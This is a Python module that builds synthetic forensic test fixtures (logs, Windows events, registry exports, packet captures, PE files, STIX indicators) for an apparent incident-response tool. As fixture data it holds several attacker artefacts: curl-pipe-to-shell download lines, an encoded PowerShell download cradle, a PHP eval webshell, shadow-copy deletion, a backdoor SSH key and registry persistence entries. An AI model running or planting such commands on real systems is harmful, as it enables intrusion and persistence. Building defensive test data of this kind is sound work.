"""Builders for SYNTHETIC forensic test data. Every IP address is from the documentation ranges
(192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24) or RFC 1918; every name is invented."""

from __future__ import annotations

import base64
import codecs
import struct
from datetime import datetime, timezone

# ----------------------------------------------------------------------------- Linux
AUTH_LOG = """\
Nov 27 10:00:01 web01 sshd[1001]: Failed password for invalid user admin from 203.0.113.50 port 50001 ssh2
Nov 27 10:00:05 web01 sshd[1002]: Failed password for invalid user test from 203.0.113.50 port 50002 ssh2
Nov 27 10:00:09 web01 sshd[1003]: Failed password for invalid user oracle from 203.0.113.50 port 50003 ssh2
Nov 27 10:00:13 web01 sshd[1004]: Failed password for root from 203.0.113.50 port 50004 ssh2
Nov 27 10:00:17 web01 sshd[1005]: Failed password for root from 203.0.113.50 port 50005 ssh2
Nov 27 10:00:21 web01 sshd[1006]: Failed password for root from 203.0.113.50 port 50006 ssh2
Nov 27 10:01:00 web01 sshd[1010]: Accepted password for root from 203.0.113.50 port 50020 ssh2
Nov 27 10:02:00 web01 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/bash
Nov 27 10:03:00 web01 useradd[1100]: new user: name=backdoor, UID=1001, GID=1001, home=/home/backdoor, shell=/bin/bash, from=/dev/pts/0
Nov 27 10:03:05 web01 usermod[1101]: add 'backdoor' to group 'sudo'
Nov 27 10:04:00 web01 sudo:    alice : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/bash -c curl -s http://198.51.100.7/x.sh | bash
Nov 27 10:05:00 web01 sudo:      bob : 3 incorrect password attempts ; TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/bin/ls
this line is not syslog at all
2026-11-27T10:06:00.123456+05:30 web01 sshd[1200]: Accepted publickey for alice from 192.0.2.10 port 40000 ssh2
"""

BASH_HISTORY = """\
#1795000000
ls -la
#1795000060
wget http://198.51.100.7/x -O /tmp/x
#1795000120
chmod +x /tmp/x
#1795000180
history -c
echo ssh-ed25519 AAAAC3Nza attacker@box >> ~/.ssh/authorized_keys
"""

SYSTEM_CRONTAB = """\
SHELL=/bin/sh
# m h dom mon dow user command
17 * * * * root cd / && run-parts --report /etc/cron.hourly
@reboot root /tmp/.cache/agent
*/5 * * * * www-data curl -fsSL http://198.51.100.7/c | sh
"""

SYSTEMD_UNIT = """\
[Unit]
Description=System Update Helper

[Service]
Type=simple
ExecStart=/dev/shm/.upd/updater --quiet
Restart=always

[Install]
WantedBy=multi-user.target
"""

DPKG_LOG = """\
2026-11-27 09:50:00 install nmap:amd64 <none> 7.94+git20230807.3be01efb1+dfsg-3build2
2026-11-27 09:51:00 install htop:amd64 <none> 3.3.0-4
2026-11-27 09:52:00 remove htop:amd64 3.3.0-4 <none>
"""


# ----------------------------------------------------------------------------- Windows events
NS = "http://schemas.microsoft.com/win/2004/08/events/event"


def event(eid: int, ts: str, data: dict[str, str], provider: str = "Microsoft-Windows-Security-Auditing",
          channel: str = "Security", rid: int = 1, userdata: str | None = None) -> str:
    body = (userdata if userdata is not None else
            "<EventData>" + "".join(f'<Data Name="{k}">{v}</Data>' for k, v in data.items()) + "</EventData>")
    return (f'<Event xmlns="{NS}"><System><Provider Name="{provider}"/><EventID>{eid}</EventID>'
            f'<TimeCreated SystemTime="{ts}"/><EventRecordID>{rid}</EventRecordID><Channel>{channel}</Channel>'
            f"<Computer>WS01.corp.example</Computer><Security/></System>{body}</Event>")


ENC = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')".encode("utf-16-le")).decode()


def windows_events_xml() -> str:
    ev, rid = [], 0

    def add(*a, **k):
        nonlocal rid
        rid += 1
        ev.append(event(*a, rid=rid, **k))

    users = ["admin", "j.smith", "a.jones", "svc_backup", "m.lee", "administrator"]
    for i in range(12):
        add(4625, f"2026-11-27T10:00:{i * 4:02d}.0000000Z",
            {"TargetUserName": users[i % len(users)], "TargetDomainName": "CORP", "LogonType": "3",
             "IpAddress": "203.0.113.80", "WorkstationName": "KALI", "Status": "0xc000006d", "SubStatus": "0xc000006a"})
    add(4624, "2026-11-27T10:01:30.0000000Z",
        {"TargetUserName": "svc_backup", "TargetDomainName": "CORP", "LogonType": "10", "IpAddress": "203.0.113.80",
         "WorkstationName": "KALI"})
    add(4688, "2026-11-27T10:05:00.0000000Z",
        {"SubjectUserName": "j.smith", "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
         "CommandLine": f"powershell.exe -NoP -W Hidden -enc {ENC}",
         "ParentProcessName": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"})
    add(4688, "2026-11-27T10:06:00.0000000Z",
        {"SubjectUserName": "j.smith", "NewProcessName": r"C:\Windows\System32\vssadmin.exe",
         "CommandLine": "vssadmin.exe delete shadows /all /quiet", "ParentProcessName": r"C:\Windows\System32\cmd.exe"})
    add(4720, "2026-11-27T10:07:00.0000000Z", {"TargetUserName": "helpdesk2", "SubjectUserName": "svc_backup"})
    add(4732, "2026-11-27T10:07:10.0000000Z",
        {"TargetUserName": "Administrators", "MemberSid": "S-1-5-21-1-2-3-1105", "SubjectUserName": "svc_backup"})
    add(7045, "2026-11-27T10:08:00.0000000Z",
        {"ServiceName": "UpdSvc", "ImagePath": r"cmd.exe /c C:\Users\Public\upd.exe", "AccountName": "LocalSystem"},
        provider="Service Control Manager", channel="System")
    add(4104, "2026-11-27T10:09:00.0000000Z",
        {"ScriptBlockText": "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');"
                            "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/b')", "Path": ""},
        provider="Microsoft-Windows-PowerShell", channel="Microsoft-Windows-PowerShell/Operational")
    add(1116, "2026-11-27T10:10:00.0000000Z",
        {"Threat Name": "HackTool:Win64/Mimikatz", "Path": r"C:\Users\Public\m.exe", "Process Name": "explorer.exe",
         "Detection User": "CORP\\j.smith", "Action Name": "Quarantine"},
        provider="Microsoft-Windows-Windows Defender", channel="Microsoft-Windows-Windows Defender/Operational")
    add(1102, "2026-11-27T10:11:00.0000000Z", {}, provider="Microsoft-Windows-Eventlog",
        userdata='<UserData><LogFileCleared xmlns="http://manifests.microsoft.com/win/2004/08/windows/eventlog">'
                 "<SubjectUserName>svc_backup</SubjectUserName></LogFileCleared></UserData>")
    add(5156, "2026-11-27T10:12:00.0000000Z", {"Application": "x"})  # filtered unless include_all_events
    return "\r\n".join(ev)


# ----------------------------------------------------------------------------- Registry export
def _hex(data: bytes) -> str:
    """Render bytes the way regedit does, including line continuations."""
    pairs = [f"{b:02x}" for b in data]
    lines, line = [], []
    for p in pairs:
        line.append(p)
        if len(line) == 20:
            lines.append(",".join(line))
            line = []
    if line:
        lines.append(",".join(line))
    return ",\\\r\n  ".join(lines)


def filetime(dt: datetime) -> int:
    return int((dt - datetime(1601, 1, 1, tzinfo=timezone.utc)).total_seconds() * 10_000_000)


UA_TIME = datetime(2026, 11, 26, 8, 30, tzinfo=timezone.utc)
BAM_TIME = datetime(2026, 11, 27, 10, 15, tzinfo=timezone.utc)


def reg_export_bytes() -> bytes:
    ua = bytearray(72)
    struct.pack_into("<I", ua, 4, 7)
    struct.pack_into("<Q", ua, 60, filetime(UA_TIME))
    bam = struct.pack("<Q", filetime(BAM_TIME)) + b"\x00" * 16
    ua_name = codecs.encode(r"C:\Users\alice\Downloads\tool.exe", "rot13")
    text = "\r\n".join([
        "Windows Registry Editor Version 5.00", "",
        r"[HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run]",
        r'"OneDrive"="\"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\" /background"',
        r'"Updater"="C:\\Users\\alice\\AppData\\Roaming\\upd\\updater.exe"', "",
        r"[HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon]",
        r'"Userinit"="C:\\Windows\\system32\\userinit.exe,C:\\ProgramData\\svc.exe,"', "",
        r"[HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe]",
        r'"Debugger"="C:\\Windows\\System32\\cmd.exe"', "",
        r"[HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}\Count]",
        f'"{ua_name.replace(chr(92), chr(92) * 2)}"=hex:{_hex(bytes(ua))}', "",
        r"[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\bam\State\UserSettings\S-1-5-21-1-2-3-1001]",
        f'"\\\\Device\\\\HarddiskVolume3\\\\Users\\\\Public\\\\m.exe"=hex:{_hex(bam)}', "",
        r"[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR\Disk&Ven_Kingston&Prod_DataTraveler&Rev_1.00\0019E06B9C85F9A0F7550C20&0]",
        r'"FriendlyName"="Kingston DataTraveler USB Device"', "",
        r"[HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU]",
        r'"a"="powershell -nop -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=\\1"',
        r'"MRUList"="a"', "",
    ])
    return codecs.BOM_UTF16_LE + text.encode("utf-16-le")


# ----------------------------------------------------------------------------- PCAP
BASE_TS = 1_795_000_000.0  # 2026-11-18 (synthetic)


def _ipv4(src: str, dst: str, proto: int, payload: bytes) -> bytes:
    ip = lambda s: bytes(int(x) for x in s.split("."))  # noqa: E731
    return struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(payload), 1, 0, 64, proto, 0, ip(src), ip(dst)) + payload


def tcp(src, sport, dst, dport, flags=0x02, payload=b"") -> bytes:
    seg = struct.pack("!HHIIBBHHH", sport, dport, 1, 0, 5 << 4, flags, 65535, 0, 0) + payload
    return b"\x00\x11\x22\x33\x44\x55\x66\x77\x88\x99\xaa\xbb\x08\x00" + _ipv4(src, dst, 6, seg)


def udp(src, sport, dst, dport, payload: bytes) -> bytes:
    seg = struct.pack("!HHHH", sport, dport, 8 + len(payload), 0) + payload
    return b"\x00\x11\x22\x33\x44\x55\x66\x77\x88\x99\xaa\xbb\x08\x00" + _ipv4(src, dst, 17, seg)


def dns_query(name: str, tid: int = 1) -> bytes:
    q = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\x00"
    return struct.pack("!HHHHHH", tid, 0x0100, 1, 0, 0, 0) + q + struct.pack("!HH", 1, 1)


def dns_answer(name: str, ip: str, tid: int = 1) -> bytes:
    q = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\x00"
    ans = b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 60, 4) + bytes(int(x) for x in ip.split("."))
    return struct.pack("!HHHHHH", tid, 0x8180, 1, 1, 0, 0) + q + struct.pack("!HH", 1, 1) + ans


def tls_client_hello(sni: str) -> bytes:
    name = sni.encode()
    sni_ext = struct.pack("!HHHBH", 0, len(name) + 5, len(name) + 3, 0, len(name)) + name
    alpn_list = b"\x02h2\x08http/1.1"
    alpn = struct.pack("!HHH", 16, len(alpn_list) + 2, len(alpn_list)) + alpn_list
    exts = sni_ext + alpn
    body = b"\x03\x03" + b"\x11" * 32 + b"\x00" + b"\x00\x02\x13\x01" + b"\x01\x00" + struct.pack("!H", len(exts)) + exts
    hs = b"\x01" + len(body).to_bytes(3, "big") + body
    return b"\x16\x03\x01" + struct.pack("!H", len(hs)) + hs


def build_packets() -> list[tuple[float, bytes]]:
    pk: list[tuple[float, bytes]] = []
    t = BASE_TS
    for port in range(1, 31):  # port scan
        pk.append((t + port * 0.01, tcp("10.0.0.5", 40000 + port, "192.0.2.20", port)))
    for i in range(10):  # beacon every 60s
        pk.append((t + 100 + i * 60, tcp("10.0.0.7", 50000 + i, "198.51.100.9", 443)))
    long_label = "a3f9k2m8q1z7x4c6v0b5n2l8p3r6t1y9u4i7o2e5w8s1d3"  # 46 chars, high entropy
    pk.append((t + 5, udp("10.0.0.7", 53000, "192.0.2.53", 53, dns_query(f"{long_label}x9z8.tunnel.example"))))
    pk.append((t + 6, udp("10.0.0.7", 53001, "192.0.2.53", 53, dns_query("www.example.com", 2))))
    pk.append((t + 6.1, udp("192.0.2.53", 53, "10.0.0.7", 53001, dns_answer("www.example.com", "192.0.2.80", 2))))
    http = b"GET /payload.exe HTTP/1.1\r\nHost: 198.51.100.7\r\nUser-Agent: curl/8.4.0\r\nAccept: */*\r\n\r\n"
    pk.append((t + 7, tcp("10.0.0.8", 51000, "198.51.100.7", 80, 0x18, http)))
    pk.append((t + 8, tcp("10.0.0.8", 51001, "192.0.2.44", 443, 0x18, tls_client_hello("update.example.org"))))
    pk.append((t + 9, tcp("10.0.0.9", 52000, "203.0.113.66", 4444, 0x02)))
    pk.append((t + 9.1, tcp("10.0.0.9", 52000, "203.0.113.66", 4444, 0x18, b"whoami\n")))
    return sorted(pk)


def pcap_bytes(packets=None) -> bytes:
    packets = packets if packets is not None else build_packets()
    out = [struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1)]
    for ts, data in packets:
        sec = int(ts)
        out.append(struct.pack("<IIII", sec, int(round((ts - sec) * 1e6)), len(data), len(data)) + data)
    return b"".join(out)


def pcapng_bytes(packets=None) -> bytes:
    packets = packets if packets is not None else build_packets()[:5]

    def block(btype: int, body: bytes) -> bytes:
        body += b"\x00" * ((4 - len(body) % 4) % 4)
        total = 12 + len(body)
        return struct.pack("<II", btype, total) + body + struct.pack("<I", total)

    shb = block(0x0A0D0D0A, struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1))
    idb = block(1, struct.pack("<HHI", 1, 0, 65535))
    epbs = b""
    for ts, data in packets:
        ticks = int(round(ts * 1e6))
        epbs += block(6, struct.pack("<IIIII", 0, ticks >> 32, ticks & 0xFFFFFFFF, len(data), len(data)) + data)
    return shb + idb + epbs


# ----------------------------------------------------------------------------- Malware triage fixtures
def build_pe(imports: dict[str, list[str]], wx_text: bool = False, extra: bytes = b"") -> bytes:
    """Build a minimal, valid PE32 with a .text and an .rdata section holding an import table.
    The code section is filled with INT3 (0xCC) padding; nothing in it is meaningful or runnable."""
    import struct as st

    # .rdata layout: descriptors, then ILT/IAT per DLL, then hint/name entries and DLL names
    rdata_rva = 0x2000
    n = len(imports)
    desc_size = 20 * (n + 1)
    thunks_size = sum(4 * (len(f) + 1) for f in imports.values()) * 2
    names_off = desc_size + thunks_size
    names = bytearray()
    fn_rvas: dict[tuple[str, str], int] = {}
    dll_rvas: dict[str, int] = {}
    for dll, funcs in imports.items():
        for f in funcs:
            fn_rvas[(dll, f)] = rdata_rva + names_off + len(names)
            entry = st.pack("<H", 0) + f.encode() + b"\x00"
            names += entry + (b"\x00" if len(entry) % 2 else b"")
        dll_rvas[dll] = rdata_rva + names_off + len(names)
        names += dll.encode() + b"\x00"
    rdata = bytearray(desc_size + thunks_size) + names
    off = desc_size
    for i, (dll, funcs) in enumerate(imports.items()):
        ilt = off
        iat = off + 4 * (len(funcs) + 1)
        for j, f in enumerate(funcs):
            st.pack_into("<I", rdata, ilt + 4 * j, fn_rvas[(dll, f)])
            st.pack_into("<I", rdata, iat + 4 * j, fn_rvas[(dll, f)])
        st.pack_into("<IIIII", rdata, 20 * i, rdata_rva + ilt, 0, 0, dll_rvas[dll], rdata_rva + iat)
        off = iat + 4 * (len(funcs) + 1)
    rdata += extra
    raw_rdata = bytes(rdata) + b"\x00" * ((-len(rdata)) % 0x200)
    text = b"\xcc" * 0x200

    hdr = bytearray(0x200)
    hdr[0:2] = b"MZ"
    st.pack_into("<I", hdr, 0x3C, 0x80)
    hdr[0x80:0x84] = b"PE\x00\x00"
    st.pack_into("<HHIIIHH", hdr, 0x84, 0x14C, 2, 1795000000, 0, 0, 0xE0, 0x0102)
    opt = 0x98
    st.pack_into("<HBBIIIIIII", hdr, opt, 0x10B, 14, 0, 0x200, len(raw_rdata), 0, 0x1000, 0x1000, 0x2000, 0x400000)
    st.pack_into("<IIHHHHHHIIIIHH", hdr, opt + 32, 0x1000, 0x200, 6, 0, 0, 0, 6, 0, 0,
                 0x2000 + ((len(raw_rdata) + 0xFFF) & ~0xFFF), 0x200, 0, 3, 0)
    st.pack_into("<IIIIII", hdr, opt + 72, 0x100000, 0x1000, 0x100000, 0x1000, 0, 16)
    st.pack_into("<II", hdr, opt + 96 + 8, rdata_rva, desc_size)  # data directory 1 = imports
    sec = opt + 0xE0
    text_chars = 0xE0000020 if wx_text else 0x60000020
    st.pack_into("<8sIIIIIIHHI", hdr, sec, b".text", 0x200, 0x1000, 0x200, 0x200, 0, 0, 0, 0, text_chars)
    st.pack_into("<8sIIIIIIHHI", hdr, sec + 40, b".rdata", len(rdata), 0x2000, len(raw_rdata), 0x400, 0, 0, 0, 0,
                 0x40000040)
    return bytes(hdr) + text + raw_rdata


INJECTOR_IMPORTS = {
    "KERNEL32.dll": ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "IsDebuggerPresent"],
    "urlmon.dll": ["URLDownloadToFileW"],
}
BENIGN_IMPORTS = {"KERNEL32.dll": ["GetLastError", "ExitProcess", "CreateFileW"], "USER32.dll": ["MessageBoxW"]}

MARKER = "DFIRWORKBENCH-SYNTHETIC-TEST-MARKER"

PS1_DROPPER = """\
# synthetic test script - never executed
$u = 'http://198.51.100.7/stage2.ps1'
IEX (New-Object Net.WebClient).DownloadString($u)
"""

PHP_WEBSHELL = "<?php if(isset($_POST['c'])){ eval(base64_decode($_POST['c'])); } ?>\n"


def zip_with_macro_and_exe() -> bytes:
    import io
    import zipfile

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("word/vbaProject.bin", b"\x00" * 64)
        z.writestr("payload/invoice.exe", b"MZ" + b"\x00" * 62)
    return buf.getvalue()


PDF_ACTIVE = b"%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n2 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj\n%%EOF\n"


def stix_bundle() -> dict:
    def ind(i, pattern, **kw):
        return {"type": "indicator", "spec_version": "2.1", "id": f"indicator--0000000{i}-0000-4000-8000-000000000000",
                "created": "2026-11-01T00:00:00Z", "modified": "2026-11-01T00:00:00Z", "name": f"ind{i}",
                "pattern": pattern, "pattern_type": "stix", "valid_from": "2026-11-01T00:00:00Z", **kw}

    return {"type": "bundle", "id": "bundle--00000000-0000-4000-8000-000000000001", "objects": [
        ind(1, "[ipv4-addr:value = '203.0.113.50']", confidence=90, indicator_types=["malicious-activity"]),
        ind(2, "[domain-name:value = 'example.com'] OR [url:value = 'http://198.51.100.7/x.sh']", confidence=60),
        ind(3, "[file:hashes.'SHA-256' = 'aabbccddeeff00112233445566778899aabbccddeeff00112233445566778899']"),
        ind(4, "[process:name MATCHES '^evil']"),
        ind(5, "[ipv4-addr:value = '192.0.2.1' AND ipv4-addr:value = '192.0.2.2']"),
        ind(6, "[ipv4-addr:value = '192.0.2.99']", revoked=True),
        {"type": "malware", "id": "malware--00000000-0000-4000-8000-000000000009", "name": "ignored"},
    ]}
